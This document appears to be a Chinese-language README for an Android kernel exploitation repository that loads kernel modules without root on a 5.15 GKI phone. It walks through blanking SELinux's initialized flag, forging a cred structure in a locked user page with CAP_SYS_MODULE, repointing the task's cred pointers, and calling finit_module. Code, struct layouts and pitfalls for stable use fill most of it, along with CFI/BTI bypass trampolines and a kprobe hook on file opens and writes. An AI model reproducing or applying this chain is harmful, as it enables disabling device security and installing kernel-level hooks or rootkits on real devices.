# noroot-lkm

Android arm64（5.15 GKI 验证过）上，不 root 也能把 .ko 装进内核。

不是提权，是跳过提权这一步。

---

## insmod 为什么非得 root

`kernel/module.c`：

```c
static int may_init_module(void)
{
        if (!capable(CAP_SYS_MODULE) || modules_disabled)
                return -EPERM;
        return 0;
}
```

`capable()` 一路走到这里：

```c
int cap_capable(const struct cred *cred, struct user_namespace *targ_ns,
                int cap, unsigned int opts)
{
        struct user_namespace *ns = targ_ns;

        for (;;) {
                if (ns == cred->user_ns)
                        return cap_raised(cred->cap_effective, cap) ? 0 : -EPERM;

                if (ns->level <= cred->user_ns->level)
                        return -EPERM;

                if (ns->parent == ns)
                        return -EPERM;

                ns = ns->parent;
        }
}
```

`capable(CAP_SYS_MODULE)` 的 `targ_ns` 是 `&init_user_ns`。

**第一关不是 cap_effective，是 `ns == cred->user_ns`。**
`user_ns` 填错，后面全白搭，直接 `-EPERM`。
`level` 是 unsigned，`init_user_ns->level == 0`，想靠 parent 爬上去也没门。

所以伪造 cred 时 `user_ns` 必须等于 `&init_user_ns`，这个地址得先泄漏出来。

---

## 三步

### 1. 让 SELinux 闭嘴

```c
static inline bool selinux_initialized(const struct selinux_state *state)
{
        return state->initialized;
}
```

```c
int security_compute_av(struct selinux_state *state, ...)
{
        if (!selinux_initialized(state)) {
                avd->allowed = 0xffffffff;
                avd->auditallow = 0;
                avd->auditdeny = 0xffffffff;
                return 0;
        }
        ...
}
```

`struct selinux_state` 头 8 字节是：

```
enforcing | checkreqprot | initialized | policycap[0..4]
   1B          1B             1B              5B
```

一次 8 字节写 0，`initialized` 归零，`security_compute_av` 走 `allowed = 0xffffffff`，后面所有 AVC 检查全放行。

不需要 `setenforce 0`，也不需要 root。这一步纯粹是内存写。

### 2. 换 cred 指针

`struct cred` 是 0xb0 字节，slab 对象，地址随机。但它的布局是固定的：

```c
struct cred {
        atomic_long_t   usage;          /* 0x00 */
        kuid_t          uid;            /* 0x08 */
        kgid_t          gid;
        kuid_t          suid;
        kgid_t          sgid;
        kuid_t          euid;
        kgid_t          egid;
        kuid_t          fsuid;
        kgid_t          fsgid;
        unsigned        securebits;
        kernel_cap_t    cap_inheritable;
        kernel_cap_t    cap_permitted;
        kernel_cap_t    cap_effective;
        kernel_cap_t    cap_bset;
        kernel_cap_t    cap_ambient;
        ...
        struct user_struct  *user;
        struct user_namespace *user_ns;
        struct group_info    *group_info;
        ...
};
```

在用户态 mmap 一页，按这个布局填好，`mlock` 住：

- `usage` 填个大数（`0x7fffffff`），理由见下面「坑」
- `uid`~`fsgid` 全 0
- `cap_effective.cap[0] = 1 << 16`（CAP_SYS_MODULE）
- `user_ns = &init_user_ns`（泄漏来的）
- `user` / `group_info` 尽量填真值，有些路径会读

然后把 `current->real_cred` 和 `current->cred` 指过去。

这一步不需要改 cred 里面的字段，改的是 `task_struct` 里的两个指针。省事、可逆、只写两次。

### 3. finit_module

```c
syscall(__NR_finit_module, fd, "", 0);
```

`may_init_module` 读到的 `cap_effective` 是刚才那页里的值，返回 0。
剩下的 vermagic / CRC / 重定位 / CFI 都是格式校验，跟权限无关，失败返回 `-ENOEXEC(8)`，能跟 `-EPERM(1)` 区分开。

---

## 模块那边还得过三关

| 关卡 | 配置 | 现象 |
|---|---|---|
| vermagic | `CONFIG_MODVERSIONS` | 字符串必须和 `uname -r` + SMP/PREEMPT/mod_unload/modversions/aarch64 拼出来的一字不差 |
| 符号 CRC | 同上 | 每个 imported symbol 的 CRC 要对上 `Module.symvers`，错一个就 `-ENOEXEC` |
| CFI / BTI | `CONFIG_CFI_CLANG`、`CONFIG_ARM64_BTI` | 间接调用要过 `__cfi_check`，入口要有 `bti c`，没有跳板就挂 |

`cfshim.s` 和 `plt_shim.s` 就是给第三关用的：手写汇编跳板，绕开编译器插的 CFI 检查，同时补上 BTI 标记。

`mini_kernel.h` 是自己裁的头文件。手上没有完整源码树的时候够用，但**结构体偏移必须自己算对**，错一个字段就是随机 panic。

---

## 坑

**usage 不能是 0，也不能让它减到 0。**

```c
static inline void put_cred(const struct cred *_cred)
{
        struct cred *cred = (struct cred *) _cred;

        if (cred) {
                validate_creds(cred, "put");
                if (atomic_long_dec_and_test(&cred->usage))
                        __put_cred(cred);
        }
}
```

`exit_creds()` 会对 `cred` 和 `real_cred` 各来一次 `put_cred`。

- `usage == 0` → `__put_cred` 里 `BUG_ON` 直接炸
- 减到 0 → `__put_cred` → `kmem_cache_free(cred_jar, cred)`，把一块**不属于 cred_jar 的用户页**塞回 slab 链表，之后随便哪个分配就崩

填 `0x7fffffff`，`atomic_long_dec_and_test` 永远是 false，`__put_cred` 永远不调，干净退出。

**页要 mlock。**
`current->cred` 指向用户页，内核里任何 `current_cred()` 都在读它。页被换出就是内核态缺页，直接 oops。

**别 fork，别 exec，别 sleep。**
多一个进程就多一份 cred 引用，多一条退出路径。`finit_module` 返回就 `_exit(0)`，不要跑 atexit、不要刷 stdio。

**kprobe 日志要能关。**
`vfs_write` 是全系统最高频的调用之一，无过滤打日志一小时就是几百 MB。
另外 `buf` 是用户态指针，内核里直接解引用迟早踩到无效页；来自 io_uring 的调用，`buf` 指向的是 `io_kiocb` 内部结构，不是业务数据，打出来会误导。

---

## 仓库结构

```
.
├── hookmod.c        kprobe 示例：do_filp_open / vfs_write
├── mini_kernel.h    裁过的内核头
├── cfshim.s         CFI 跳板
├── plt_shim.s       PLT 跳板
└── loader/          用户态加载器
```

`hookmod.c` 里两个 target 的声明长这样，参数个数和类型要对齐内核 ABI：

```c
#define N_TARGETS 2

static const tgt g_targets[N_TARGETS] = {
        { "do_filp_open", 3, 2, 0,  256, { "dfd", "pathname", "op" } },
        { "vfs_write",    4, 1, 1, 1000, { "file", "buf", "count" } },
};
```

---

## 环境

- iQOO Neo9 / PD2338，`5.15.197-g7f6cc9256dde-dirty`，Android 16
- 需要内核符号偏移表（`task_struct` / `selinux_state`），每台机器、每次开机都不同
- 需要一个「把 8 字节写到指定地址」的原语。本文用的是 98260（PI futex rt_mutex owner 竞态），别的漏洞给这个能力也行

---

## 免责

仅供学习研究，用在你自己的设备上。
